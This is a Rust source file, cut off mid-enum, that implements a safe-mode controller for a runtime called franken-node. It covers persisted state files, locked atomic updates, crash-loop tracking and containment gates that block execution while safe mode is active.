//! bd-k6o: Deterministic safe-mode startup and operation flags.
//!
//! Provides a first-class safe-mode operating state with deterministic entry
//! conditions, explicit capability restrictions, and a verified exit path back
//! to normal operation.
//!
//! # Event Codes
//!
//! - **SMO-001**: Safe-mode activated (any trigger).
//! - **SMO-002**: Capability restricted due to safe-mode policy.
//! - **SMO-003**: Flag conflict or redundancy detected.
//! - **SMO-004**: Degraded state entered (automatic trigger).
//! - **SMO-005**: Safe-mode deactivated after verified recovery.
//!
//! # Invariants
//!
//! - **INV-SMO-DETERMINISTIC**: Given identical flags, environment, and config,
//!   safe-mode entry produces the same capability set, logging level, and trust
//!   re-verification sequence.
//! - **INV-SMO-RESTRICTED**: In safe mode, non-essential extensions are never
//!   loaded, trust delegations are never issued, and trust ledger writes require
//!   explicit operator confirmation.
//! - **INV-SMO-FLAGPARSE**: All operation flags are parsed deterministically.
//!   Unknown flags produce a structured error.
//! - **INV-SMO-RECOVERY**: Exiting safe mode requires explicit operator action.

use std::collections::BTreeSet;
use std::fmt;

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::security::constant_time;

/// Maximum size of the existing unsigned operator controller on disk.
pub const MAX_SAFE_MODE_STATE_BYTES: u64 = 16 << 20;

/// Read the controller used by the safe-mode CLI and execution admission.
///
/// Only an absent directory entry is inactive. A malformed, unreadable,
/// oversized, or non-regular state is an error. Once a state entry has been
/// observed, a racing removal must not silently turn that restriction off.
pub fn read_persisted_safe_mode(
    state_path: &std::path::Path,
) -> anyhow::Result<Option<SafeModeController>> {
    use anyhow::Context;
    use std::fs::File;
    use std::io::Read;

    let metadata = match std::fs::symlink_metadata(state_path) {
        Ok(metadata) => metadata,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(error) => {
            return Err(error)
                .with_context(|| format!("inspect safe-mode state {}", state_path.display()));
        }
    };
    anyhow::ensure!(
        metadata.is_file(),
        "safe-mode state must be a regular file: {}",
        state_path.display()
    );
    #[cfg(unix)]
    let file = {
        use rustix::fs::{Mode, OFlags, open};
        File::from(
            open(
                state_path,
                OFlags::RDONLY | OFlags::NOFOLLOW | OFlags::NONBLOCK | OFlags::CLOEXEC,
                Mode::empty(),
            )
            .with_context(|| format!("open safe-mode state {}", state_path.display()))?,
        )
    };
    #[cfg(not(unix))]
    let file = File::open(state_path)
        .with_context(|| format!("open safe-mode state {}", state_path.display()))?;
    let metadata = file
        .metadata()
        .with_context(|| format!("inspect opened safe-mode state {}", state_path.display()))?;
    anyhow::ensure!(
        metadata.is_file(),
        "opened safe-mode state must be a regular file: {}",
        state_path.display()
    );
    anyhow::ensure!(
        metadata.len() <= MAX_SAFE_MODE_STATE_BYTES,
        "Safe-mode state file too large: {} bytes (limit: {} bytes): {}",
        metadata.len(),
        MAX_SAFE_MODE_STATE_BYTES,
        state_path.display()
    );
    let mut bytes = Vec::new();
    file.take(MAX_SAFE_MODE_STATE_BYTES + 1)
        .read_to_end(&mut bytes)
        .with_context(|| format!("read safe-mode state {}", state_path.display()))?;
    anyhow::ensure!(
        bytes.len() as u64 <= MAX_SAFE_MODE_STATE_BYTES,
        "Safe-mode state file too large: {} bytes (limit: {} bytes): {}",
        bytes.len(),
        MAX_SAFE_MODE_STATE_BYTES,
        state_path.display()
    );
    let controller = serde_json::from_slice(&bytes)
        .with_context(|| format!("invalid safe-mode state {}", state_path.display()))?;
    Ok(Some(controller))
}

/// Serialize controller mutations across CLI processes and native supervisors.
///
/// The sibling lock survives replacement of the state file. Readers observe a
/// complete old or new controller; a callback error leaves the old state intact.
/// To retain an audit entry for a denied operation, return that denial as a value
/// inside Ok, then handle it after this transaction has committed.
pub fn update_persisted_safe_mode<T>(
    state_path: &std::path::Path,
    missing_as_inactive: bool,
    update: impl FnOnce(&mut SafeModeController) -> anyhow::Result<T>,
) -> anyhow::Result<T> {
    use anyhow::Context;
    use std::fs::File;
    use std::io::Write;
    use std::path::Path;

    anyhow::ensure!(
        state_path.file_name().is_some(),
        "safe-mode state path must name a file"
    );
    let parent = state_path
        .parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        .unwrap_or_else(|| Path::new("."));
    // Remember newly created directories so their entries can also be synced.
    let mut new_directories = Vec::new();
    let mut directory = parent;
    while !directory.try_exists()? {
        new_directories.push(directory.to_path_buf());
        directory = directory
            .parent()
            .filter(|parent| !parent.as_os_str().is_empty())
            .unwrap_or_else(|| Path::new("."));
    }
    std::fs::create_dir_all(parent)
        .with_context(|| format!("create safe-mode state directory {}", parent.display()))?;
    let lock_path = state_path.with_extension("lock");
    #[cfg(unix)]
    let lock = {
        use rustix::fs::{Mode, OFlags, open};
        File::from(
            open(
                &lock_path,
                OFlags::RDWR
                    | OFlags::CREATE
                    | OFlags::NOFOLLOW
                    | OFlags::NONBLOCK
                    | OFlags::CLOEXEC,
                Mode::RUSR | Mode::WUSR,
            )
            .with_context(|| format!("open safe-mode lock {}", lock_path.display()))?,
        )
    };
    #[cfg(not(unix))]
    let lock = {
        if let Ok(metadata) = std::fs::symlink_metadata(&lock_path) {
            anyhow::ensure!(metadata.is_file(), "safe-mode lock must be a regular file");
        }
        std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .create(true)
            .truncate(false)
            .open(&lock_path)
            .with_context(|| format!("open safe-mode lock {}", lock_path.display()))?
    };
    anyhow::ensure!(
        lock.metadata()?.is_file(),
        "safe-mode lock must be a regular file: {}",
        lock_path.display()
    );
    fs2::FileExt::lock_exclusive(&lock)
        .with_context(|| format!("lock safe-mode state {}", state_path.display()))?;
    let mut controller = match read_persisted_safe_mode(state_path)? {
        Some(controller) => controller,
        None if missing_as_inactive => SafeModeController::with_default_config(),
        None => anyhow::bail!("safe-mode state is unavailable at {}", state_path.display()),
    };
    let result = update(&mut controller)?;
    let bytes = serde_json::to_vec_pretty(&controller).context("serialize safe-mode state")?;
    anyhow::ensure!(
        bytes.len() as u64 <= MAX_SAFE_MODE_STATE_BYTES,
        "Safe-mode state file too large: {} bytes (limit: {} bytes): {}",
        bytes.len(),
        MAX_SAFE_MODE_STATE_BYTES,
        state_path.display()
    );
    let mut temporary =
        tempfile::NamedTempFile::new_in(parent).context("create temporary safe-mode state")?;
    temporary
        .write_all(&bytes)
        .context("write temporary safe-mode state")?;
    temporary
        .as_file()
        .sync_all()
        .context("sync temporary safe-mode state")?;
    temporary
        .persist(state_path)
        .map_err(|error| error.error)
        .with_context(|| {
            format!(
                "atomically replace safe-mode state {}",
                state_path.display()
            )
        })?;
    #[cfg(unix)]
    {
        File::open(parent)
            .and_then(|directory| directory.sync_all())
            .context("sync safe-mode state directory")?;
        for directory in &new_directories {
            let entry_parent = directory
                .parent()
                .filter(|parent| !parent.as_os_str().is_empty())
                .unwrap_or_else(|| Path::new("."));
            File::open(entry_parent)
                .and_then(|parent| parent.sync_all())
                .context("sync newly created safe-mode directory entry")?;
        }
    }
    // Dropping the stable lock file releases the lock on every return path.
    drop(lock);
    Ok(result)
}

const MAX_NATIVE_CRASH_RECORDS: usize = 4096;
const MAX_NATIVE_CRASH_THRESHOLD: u32 = 1024;
const MAX_NATIVE_CRASH_WINDOW_SECS: u64 = 86_400;

/// A parent-observed native panic, retained in the unsigned operator state.
/// The capture path names the separately signed session-key binding; this
/// record does not itself authenticate the panic outcome or the program bytes.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
struct NativeCrashRecord {
    session_nonce: String,
    entrypoint: String,
    observed_at_epoch_secs: u64,
    cleanup_successful: bool,
    evidence_capture_path: String,
    #[serde(default)]
    retired: bool,
}

impl NativeCrashRecord {
    fn same_observation(&self, other: &Self) -> bool {
        self.session_nonce == other.session_nonce
            && self.entrypoint == other.entrypoint
            && self.observed_at_epoch_secs == other.observed_at_epoch_secs
            && self.cleanup_successful == other.cleanup_successful
            && self.evidence_capture_path == other.evidence_capture_path
    }

    fn in_window(&self, now: u64, window_secs: u64) -> bool {
        self.observed_at_epoch_secs <= now && now - self.observed_at_epoch_secs <= window_secs
    }
}

/// Durable result attached to the original native panic error.
#[derive(Debug, Clone, Serialize)]
pub struct CrashLoopObservation {
    pub session_nonce: String,
    pub entrypoint: String,
    pub observed_at_epoch_secs: u64,
    pub crashes_in_window: u32,
    pub threshold: u32,
    pub window_secs: u64,
    /// True when this nonce is still retained, including after recovery.
    pub duplicate: bool,
    /// Whether this observation contributes to the current crash window.
    /// An expired or explicitly retired observation never contributes again.
    pub counted: bool,
    pub safe_mode_active: bool,
    pub safe_mode_activated: bool,
    pub state_path: String,
    /// Counter ambiguity activates safe mode without claiming a crash threshold
    /// was reached. The operator must resolve this cause before recovery.
    pub tracking_failure: Option<String>,
}

/// Record one immutable observation from the native supervisor.
///
/// The dispatcher calls this only for its validated typed panic outcome.
/// This API accepts caller-supplied metadata; it is not a panic authenticator.
/// Project and entrypoint paths must be the absolute normalized paths retained
/// before execution. Do not reopen the entrypoint after a crash: the guest may
/// have renamed or removed it. A duplicate retains its original observation
/// time, so replaying an expired attempt cannot revive its contribution.
pub fn record_native_crash(
    project_root: &std::path::Path,
    entrypoint: &std::path::Path,
    session_nonce: &str,
    observed_at_epoch_secs: u64,
    cleanup_successful: bool,
    evidence_capture_path: &std::path::Path,
) -> anyhow::Result<CrashLoopObservation> {
    use anyhow::Context;
    use std::path::Component;

    anyhow::ensure!(
        project_root.is_absolute() && entrypoint.is_absolute(),
        "native crash paths must be absolute"
    );
    anyhow::ensure!(
        !project_root
            .components()
            .chain(entrypoint.components())
            .any(|component| matches!(component, Component::ParentDir | Component::CurDir)),
        "native crash paths must be normalized"
    );
    let relative = entrypoint
        .strip_prefix(project_root)
        .context("native crash entrypoint is outside its project scope")?;
    anyhow::ensure!(
        !relative.as_os_str().is_empty(),
        "native crash entrypoint must name a file within its project scope"
    );
    let nonce =
        uuid::Uuid::parse_str(session_nonce).context("invalid native crash session nonce")?;
    anyhow::ensure!(
        nonce.to_string() == session_nonce,
        "native crash session nonce must use canonical UUID spelling"
    );
    let record = NativeCrashRecord {
        session_nonce: session_nonce.to_string(),
        entrypoint: entrypoint
            .to_str()
            .context("native crash entrypoint is not UTF-8")?
            .to_string(),
        observed_at_epoch_secs,
        cleanup_successful,
        evidence_capture_path: evidence_capture_path
            .to_str()
            .context("native crash evidence capture path is not UTF-8")?
            .to_string(),
        retired: false,
    };
    let state_path = project_root.join(".franken-node/safe-mode/state.json");
    update_persisted_safe_mode(&state_path, true, |controller| {
        // Sample inside the lock: observations may arrive out of order, while
        // transaction times are serialized and can detect wall-clock rollback.
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .context("system clock predates the Unix epoch")?
            .as_secs();
        controller.observe_native_crash(record, now, &state_path)
    })
}

/// Refuse a new application execution in an active operator safe-mode scope.
///
/// A scope is the directory containing .franken-node/safe-mode/state.json.
/// Every ancestor of the canonical entrypoint is consulted, so a nested target,
/// an absolute path, or an inactive child scope cannot bypass an active parent.
/// This is the CLI's unsigned local operator control, not an authenticated
/// defense against a principal that can modify the operator's files. The native
/// supervisor also consults these scopes while an admitted execution is running.
pub fn enforce_run_safe_mode(entrypoint: &std::path::Path) -> anyhow::Result<()> {
    use anyhow::Context;

    let entrypoint = entrypoint
        .canonicalize()
        .with_context(|| format!("resolve safe-mode run entrypoint {}", entrypoint.display()))?;
    anyhow::ensure!(
        entrypoint.is_file(),
        "safe-mode run entrypoint must be a file"
    );
    enforce_admitted_run_safe_mode(&entrypoint)
}

/// Retain the original project scope when validation executes a private copy.
/// The copied guest workspace must not replace the operator's control ancestry.
#[derive(Debug, Clone)]
pub struct AdmittedSafeModeProject {
    root: std::path::PathBuf,
}

impl AdmittedSafeModeProject {
    pub fn capture(project_root: &std::path::Path) -> anyhow::Result<Self> {
        use anyhow::Context;

        let root = project_root.canonicalize().with_context(|| {
            format!("resolve safe-mode project scope {}", project_root.display())
        })?;
        anyhow::ensure!(root.is_dir(), "safe-mode project scope must be a directory");
        let scope = Self { root };
        scope.enforce()?;
        Ok(scope)
    }

    pub fn root(&self) -> &std::path::Path {
        &self.root
    }

    /// Consult the captured ancestry again, without resolving a guest-modified
    /// entrypoint or substituting the temporary execution directory.
    pub fn enforce(&self) -> anyhow::Result<()> {
        enforce_safe_mode_ancestors(&self.root)
    }

    /// Retain operator containment when the project is executed by a reference
    /// runtime or a private validation copy. Engine-enabled product builds also
    /// consult the native fleet admission fences for the complete ancestry.
    /// Standalone tools without the engine retain their safe-mode-only scope.
    pub fn enforce_reference_execution(&self) -> anyhow::Result<()> {
        self.enforce()?;
        #[cfg(feature = "engine")]
        crate::ops::native_session_inventory::enforce_reference_admission(&self.root)?;
        Ok(())
    }

    /// Retain containment for a planned descendant directory even before a
    /// build creates it. The canonical project was admitted independently;
    /// this relative scope adds restrictions and never grants file access.
    /// Do not canonicalize live paths here: a guest may rename an ancestor,
    /// but that must not detach execution from the retained operator scope.
    pub fn enforce_relative_execution_scope(
        &self,
        directory: &std::path::Path,
    ) -> anyhow::Result<()> {
        use std::path::Component;
        anyhow::ensure!(
            !directory.is_absolute()
                && directory.as_os_str().as_encoded_bytes().len() <= 4096
                && !directory.as_os_str().as_encoded_bytes().contains(&0)
                && directory.components().count() <= 128
                && directory
                    .components()
                    .all(|component| matches!(component, Component::Normal(_))),
            "planned execution scope must be a bounded normalized project-relative directory"
        );
        // A root entry's parent relative to this project is the empty path.
        // Joining it adds a trailing separator and changes the fleet key.
        // Recheck the retained root directly, including live restrictions.
        if directory.as_os_str().is_empty() {
            return self.enforce_reference_execution();
        }
        let scope = self.root.join(directory);
        enforce_safe_mode_ancestors(&scope)?;
        #[cfg(feature = "engine")]
        crate::ops::native_session_inventory::enforce_reference_admission(&scope)?;
        Ok(())
    }
}

/// Check a whole project, including empty projects and ancestor restrictions.
pub fn enforce_project_safe_mode(project_root: &std::path::Path) -> anyhow::Result<()> {
    AdmittedSafeModeProject::capture(project_root).map(|_| ())
}

/// An additional operator scope retained by a native run. Deployment releases
/// may live outside their supervisor's project, so the release entrypoint alone
/// cannot identify every scope that must remain in force. This restriction is
/// carried in the authenticated worker admission and never grants authority.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct AdmittedSafeModeScope {
    anchor: std::path::PathBuf,
}

impl AdmittedSafeModeScope {
    /// Capture an existing, canonical supervisor file (the deployment lock).
    /// Require the supplied path to be resolved already, preventing a replaced
    /// symlink from silently selecting another operator scope at child startup.
    pub fn capture(anchor: &std::path::Path) -> anyhow::Result<Self> {
        use anyhow::Context;

        let scope = Self {
            anchor: anchor.to_path_buf(),
        };
        scope.validate()?;
        let canonical = anchor.canonicalize().with_context(|| {
            format!(
                "resolve admitted operator scope anchor {}",
                anchor.display()
            )
        })?;
        anyhow::ensure!(
            canonical.as_path() == anchor && canonical.is_file(),
            "admitted operator scope anchor must be an existing canonical file"
        );
        scope.enforce()?;
        Ok(scope)
    }

    /// Validate the retained representation after authenticated deserialization.
    /// Scope checks use bounded, absolute ancestry, never caller-relative paths.
    pub(crate) fn validate(&self) -> anyhow::Result<()> {
        anyhow::ensure!(
            self.anchor.is_absolute()
                && self.anchor.parent().is_some()
                && self.anchor.as_os_str().as_encoded_bytes().len() <= 4096
                && !self.anchor.as_os_str().as_encoded_bytes().contains(&0)
                && self.anchor.components().count() <= 128
                && !self.anchor.components().any(|component| {
                    matches!(
                        component,
                        std::path::Component::CurDir | std::path::Component::ParentDir
                    )
                }),
            "admitted operator scope anchor must be a bounded absolute resolved file path"
        );
        Ok(())
    }

    /// Recheck the original ancestry without reopening or resolving the anchor.
    /// Renaming the admitted file must not detach a running session from the
    /// operator's scope. Existing malformed-state refusals remain in force.
    pub fn enforce(&self) -> anyhow::Result<()> {
        self.validate()?;
        enforce_admitted_run_safe_mode(&self.anchor)
    }

    /// Apply reference-execution controls to this retained capsule/operator
    /// anchor without reopening or resolving the original file. Native fleet
    /// fences are available only in engine-enabled product builds.
    pub fn enforce_reference_execution(&self) -> anyhow::Result<()> {
        self.enforce()?;
        #[cfg(feature = "engine")]
        {
            use anyhow::Context as _;
            let root = self
                .anchor
                .parent()
                .context("reference scope has no parent")?;
            crate::ops::native_session_inventory::enforce_reference_admission(root)?;
        }
        Ok(())
    }

    /// Bind a deployment's additional fleet project to the same retained
    /// operator anchor. Validate the captured spelling without reopening it:
    /// moving the lock after launch must not detach the running worker.
    pub fn validate_project_root(&self, project_root: &std::path::Path) -> anyhow::Result<()> {
        self.validate()?;
        let normalized: std::path::PathBuf = project_root.components().collect();
        anyhow::ensure!(
            project_root.is_absolute()
                && project_root.as_os_str().len() <= 4096
                && project_root.components().count() <= 128
                && !project_root.as_os_str().as_encoded_bytes().contains(&0)
                && project_root.to_str().is_some()
                && project_root.components().all(|component| matches!(
                    component,
                    std::path::Component::RootDir | std::path::Component::Normal(_)
                ))
                && normalized.as_os_str() == project_root.as_os_str()
                && self.anchor.starts_with(project_root)
                && self.anchor != project_root,
            "admitted operator project must be a bounded normalized absolute ancestor of its control anchor"
        );
        Ok(())
    }
}

/// Scope class evaluated when acquiring a [`GuestExecutionPermit`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ContainmentScopeKind {
    Project,
    Entrypoint,
    DeployRelease,
}

impl std::fmt::Display for ContainmentScopeKind {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Project => write!(f, "project"),
            Self::Entrypoint => write!(f, "entrypoint"),
            Self::DeployRelease => write!(f, "deploy_release"),
        }
    }
}

/// Structured refusal emitted by [`ContainmentGate`] when safe-mode containment
/// blocks guest, validation, lockstep, or deployment execution.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ContainmentDenial {
    pub scope_kind: ContainmentScopeKind,
    pub target_path: String,
    pub reason: String,
}

impl std::fmt::Display for ContainmentDenial {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(
            f,
            "containment gate refused {} `{}`: {}",
            self.scope_kind, self.target_path, self.reason
        )
    }
}

impl std::error::Error for ContainmentDenial {}

/// Typestate-sealed proof that operator safe-mode containment was checked for
/// a canonical project, retained entrypoint origins, and optional supervisor anchor.
///
/// Deliberately implements neither `Clone`, `Default`, nor `Deserialize`: a
/// permit can only be minted by [`ContainmentGate`] after verifying persisted
/// controller state across the full canonical ancestry.
#[must_use = "retain the guest execution permit across staging/spawn and call recheck() at execution boundaries"]
#[derive(Debug)]
pub struct GuestExecutionPermit {
    scope_kind: ContainmentScopeKind,
    project_scope: AdmittedSafeModeProject,
    entrypoint: Option<std::path::PathBuf>,
    resolved_entrypoint: Option<std::path::PathBuf>,
    requested_directory: Option<std::path::PathBuf>,
    operator_scope: Option<AdmittedSafeModeScope>,
    _sealed: (),
}

impl GuestExecutionPermit {
    pub fn scope_kind(&self) -> ContainmentScopeKind {
        self.scope_kind
    }

    pub fn project_root(&self) -> &std::path::Path {
        self.project_scope.root()
    }

    pub fn entrypoint(&self) -> Option<&std::path::Path> {
        self.entrypoint.as_deref()
    }

    pub fn admitted_project(&self) -> &AdmittedSafeModeProject {
        &self.project_scope
    }

    /// Keep the original package-directory scope alongside the selected file.
    /// The project scope already includes the root directory.
    pub fn with_capsule_directory(
        mut self,
        relative: &std::path::Path,
    ) -> Result<Self, ContainmentDenial> {
        if relative != std::path::Path::new(".") {
            let valid = relative.to_str().is_some_and(|name| {
                !name.is_empty()
                    && name.len() <= 4096
                    && !name.contains(['\\', '\0'])
                    && name.split('/').count() <= 128
                    && name.split('/').all(|part| !matches!(part, "" | "." | ".."))
            });
            if !valid {
                return Err(ContainmentDenial {
                    scope_kind: self.scope_kind,
                    target_path: relative.display().to_string(),
                    reason: "capsule directory must be inside the release root".to_owned(),
                });
            }
            self.requested_directory = Some(self.project_scope.root().join(relative));
        }
        self.recheck()?;
        Ok(self)
    }

    /// Re-verify all retained scopes without re-resolving guest-modifiable symlinks.
    pub fn recheck(&self) -> Result<(), ContainmentDenial> {
        let scope_kind = self.scope_kind;
        self.project_scope
            .enforce()
            .map_err(|err| ContainmentDenial {
                scope_kind,
                target_path: self.project_scope.root().display().to_string(),
                reason: format!("{err:#}"),
            })?;
        for entrypoint in self
            .entrypoint
            .iter()
            .chain(self.resolved_entrypoint.iter())
        {
            enforce_admitted_run_safe_mode(entrypoint).map_err(|err| ContainmentDenial {
                scope_kind,
                target_path: entrypoint.display().to_string(),
                reason: format!("{err:#}"),
            })?;
        }
        if let Some(directory) = &self.requested_directory {
            enforce_admitted_directory_safe_mode(directory).map_err(|err| ContainmentDenial {
                scope_kind,
                target_path: directory.display().to_string(),
                reason: format!("{err:#}"),
            })?;
        }
        if let Some(operator_scope) = &self.operator_scope {
            operator_scope.enforce().map_err(|err| ContainmentDenial {
                scope_kind,
                target_path: operator_scope.anchor.display().to_string(),
                reason: format!("{err:#}"),
            })?;
        }
        Ok(())
    }
}

/// Sealed constructor namespace for [`GuestExecutionPermit`].
pub struct ContainmentGate;

impl ContainmentGate {
    pub fn acquire_project(
        project_root: &std::path::Path,
    ) -> Result<GuestExecutionPermit, ContainmentDenial> {
        let project_scope =
            AdmittedSafeModeProject::capture(project_root).map_err(|err| ContainmentDenial {
                scope_kind: ContainmentScopeKind::Project,
                target_path: project_root.display().to_string(),
                reason: format!("{err:#}"),
            })?;
        Ok(GuestExecutionPermit {
            scope_kind: ContainmentScopeKind::Project,
            project_scope,
            entrypoint: None,
            resolved_entrypoint: None,
            requested_directory: None,
            operator_scope: None,
            _sealed: (),
        })
    }

    pub fn acquire_entrypoint(
        project_root: &std::path::Path,
        entrypoint: &std::path::Path,
    ) -> Result<GuestExecutionPermit, ContainmentDenial> {
        let project_scope =
            AdmittedSafeModeProject::capture(project_root).map_err(|err| ContainmentDenial {
                scope_kind: ContainmentScopeKind::Entrypoint,
                target_path: project_root.display().to_string(),
                reason: format!("{err:#}"),
            })?;
        let canonical_entry = entrypoint.canonicalize().map_err(|err| ContainmentDenial {
            scope_kind: ContainmentScopeKind::Entrypoint,
            target_path: entrypoint.display().to_string(),
            reason: format!(
                "resolve safe-mode run entrypoint {}: {err}",
                entrypoint.display()
            ),
        })?;
        if !canonical_entry.is_file() {
            return Err(ContainmentDenial {
                scope_kind: ContainmentScopeKind::Entrypoint,
                target_path: canonical_entry.display().to_string(),
                reason: "safe-mode run entrypoint must be a file".to_string(),
            });
        }
        enforce_admitted_run_safe_mode(&canonical_entry).map_err(|err| ContainmentDenial {
            scope_kind: ContainmentScopeKind::Entrypoint,
            target_path: canonical_entry.display().to_string(),
            reason: format!("{err:#}"),
        })?;
        Ok(GuestExecutionPermit {
            scope_kind: ContainmentScopeKind::Entrypoint,
            project_scope,
            entrypoint: Some(canonical_entry),
            resolved_entrypoint: None,
            requested_directory: None,
            operator_scope: None,
            _sealed: (),
        })
    }

    /// Retain containment for a source capsule's authenticated requested and
    /// resolved origins. The caller must replay and authenticate the capsule
    /// before supplying these relative paths. Source leaves need not exist;
    /// persisted controller state is checked using both original ancestries.
    pub fn acquire_deploy_capsule(
        release_dir: &std::path::Path,
        requested_origin: &std::path::Path,
        resolved_origin: &std::path::Path,
        operator_anchor: Option<&std::path::Path>,
    ) -> Result<GuestExecutionPermit, ContainmentDenial> {
        let scope_kind = ContainmentScopeKind::DeployRelease;
        let deny = |path: &std::path::Path, reason: String| ContainmentDenial {
            scope_kind,
            target_path: path.display().to_string(),
            reason,
        };
        let project_scope = AdmittedSafeModeProject::capture(release_dir)
            .map_err(|err| deny(release_dir, format!("{err:#}")))?;
        if project_scope.root() != release_dir {
            return Err(deny(
                release_dir,
                "capsule release root must retain its canonical spelling".to_string(),
            ));
        }
        let logical_origin = |relative: &std::path::Path| {
            let valid = relative.to_str().is_some_and(|text| {
                !text.is_empty()
                    && text.len() <= 4096
                    && !text.contains('\\')
                    && !text.contains('\0')
                    && text.split('/').all(|part| !matches!(part, "" | "." | ".."))
                    && relative.components().count() <= 128
                    && relative
                        .components()
                        .all(|part| matches!(part, std::path::Component::Normal(_)))
            });
            if !valid {
                return Err(deny(
                    relative,
                    "capsule source origin must be a bounded normalized relative path".to_string(),
                ));
            }
            Ok(project_scope.root().join(relative))
        };
        let entrypoint = logical_origin(requested_origin)?;
        let resolved_entrypoint = logical_origin(resolved_origin)?;
        let operator_scope = operator_anchor
            .map(|anchor| {
                AdmittedSafeModeScope::capture(anchor)
                    .map_err(|err| deny(anchor, format!("{err:#}")))
            })
            .transpose()?;
        let permit = GuestExecutionPermit {
            scope_kind,
            project_scope,
            entrypoint: Some(entrypoint),
            resolved_entrypoint: Some(resolved_entrypoint),
            requested_directory: None,
            operator_scope,
            _sealed: (),
        };
        permit.recheck()?;
        Ok(permit)
    }

    pub fn acquire_deploy_release(
        release_dir: &std::path::Path,
        entrypoint: &std::path::Path,
        operator_anchor: Option<&std::path::Path>,
    ) -> Result<GuestExecutionPermit, ContainmentDenial> {
        let mut permit = Self::acquire_entrypoint(release_dir, entrypoint).map_err(|mut err| {
            err.scope_kind = ContainmentScopeKind::DeployRelease;
            err
        })?;
        permit.scope_kind = ContainmentScopeKind::DeployRelease;
        if let Some(anchor) = operator_anchor {
            let scope =
                AdmittedSafeModeScope::capture(anchor).map_err(|err| ContainmentDenial {
                    scope_kind: ContainmentScopeKind::DeployRelease,
                    target_path: anchor.display().to_string(),
                    reason: format!("{err:#}"),
                })?;
            permit.operator_scope = Some(scope);
        }
        Ok(permit)
    }
}

/// Recheck the scopes retained at native admission without reopening the entry
/// source. A guest may legitimately rename or remove its source after loading;
/// that must neither bypass the original scope nor invent an admission failure.
pub(crate) fn enforce_admitted_run_safe_mode(entrypoint: &std::path::Path) -> anyhow::Result<()> {
    use anyhow::Context;

    anyhow::ensure!(
        entrypoint.is_absolute()
            && !entrypoint.components().any(|component| {
                matches!(
                    component,
                    std::path::Component::CurDir | std::path::Component::ParentDir
                )
            }),
        "admitted safe-mode entrypoint must be an absolute resolved path"
    );
    let parent = entrypoint
        .parent()
        .context("safe-mode run entrypoint has no parent directory")?;
    enforce_safe_mode_ancestors(parent)
}

/// Recheck an authenticated directory operand and every enclosing safe-mode
/// scope, including when its selected source has a different physical origin.
pub(crate) fn enforce_admitted_directory_safe_mode(
    directory: &std::path::Path,
) -> anyhow::Result<()> {
    anyhow::ensure!(
        directory.is_absolute()
            && directory.components().all(|component| !matches!(
                component,
                std::path::Component::CurDir | std::path::Component::ParentDir
            )),
        "admitted safe-mode directory must be an absolute resolved path"
    );
    enforce_safe_mode_ancestors(directory)
}

fn enforce_safe_mode_ancestors(root: &std::path::Path) -> anyhow::Result<()> {
    for scope in root.ancestors() {
        let state_path = scope.join(".franken-node/safe-mode/state.json");
        if let Some(controller) = read_persisted_safe_mode(&state_path)?
            && controller.is_active()
        {
            return Err(crate::ActionableError::new(
                format!(
                    "run blocked by active safe mode at {}; inspect and recover this scope from {}",
                    state_path.display(),
                    scope.display()
                ),
                "franken-node safe-mode status --json",
            )
            .into());
        }
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// Event codes
// ---------------------------------------------------------------------------

/// SMO-001: Safe-mode activated.
pub const SMO_001_SAFE_MODE_ACTIVATED: &str = "SMO-001";

/// SMO-002: Capability restricted.
pub const SMO_002_CAPABILITY_RESTRICTED: &str = "SMO-002";

/// SMO-003: Flag conflict or redundancy detected.
pub const SMO_003_FLAG_CONFLICT: &str = "SMO-003";

/// SMO-004: Degraded state entered (automatic trigger).
pub const SMO_004_DEGRADED_STATE_ENTERED: &str = "SMO-004";

/// SMO-005: Safe-mode deactivated after verified recovery.
pub const SMO_005_SAFE_MODE_DEACTIVATED: &str = "SMO-005";

/// SMO-006: Trust re-verification completed on entry.
pub const SMO_006_TRUST_REVERIFICATION: &str = "SMO-006";

/// SMO-007: Safe-mode exit clearance receipt emitted.
pub const SMO_007_EXIT_CLEARANCE: &str = "SMO-007";

// ---------------------------------------------------------------------------
// Invariant tags
// ---------------------------------------------------------------------------

/// INV-SMO-DETERMINISTIC
pub const INV_SMO_DETERMINISTIC: &str = "INV-SMO-DETERMINISTIC";

/// INV-SMO-RESTRICTED
pub const INV_SMO_RESTRICTED: &str = "INV-SMO-RESTRICTED";

/// INV-SMO-FLAGPARSE
pub const INV_SMO_FLAGPARSE: &str = "INV-SMO-FLAGPARSE";

/// INV-SMO-RECOVERY
pub const INV_SMO_RECOVERY: &str = "INV-SMO-RECOVERY";

use crate::capacity_defaults::aliases::{MAX_AUDIT_LOG_ENTRIES, MAX_EVENTS};

// ---------------------------------------------------------------------------
// Types
// ---------------------------------------------------------------------------

/// Reason why safe mode was entered.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum SafeModeEntryReason {
    /// Explicit `--safe-mode` CLI flag.
    ExplicitFlag,
    /// `FRANKEN_SAFE_MODE=1` environment variable.
    EnvironmentVariable,
    /// `safe_mode: true` in configuration file.
    ConfigField,
    /// Trust state corruption detected.
    TrustCorruption,
    /// Crash loop threshold exceeded.
    CrashLoop {
        /// Number of crashes in the window.
        crash_count: u32,
        /// Window duration in seconds.
        window_secs: u64,
    },
    /// Crash accounting cannot safely continue until the operator intervenes.
    CrashTrackingFailure { detail: String },
    /// Control epoch mismatch with federation peers.
    EpochMismatch { local_epoch: u64, peer_epoch: u64 },
}

impl fmt::Display for SafeModeEntryReason {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::ExplicitFlag => write!(f, "explicit_flag"),
            Self::EnvironmentVariable => write!(f, "environment_variable"),
            Self::ConfigField => write!(f, "config_field"),
            Self::TrustCorruption => write!(f, "trust_corruption"),
            Self::CrashLoop {
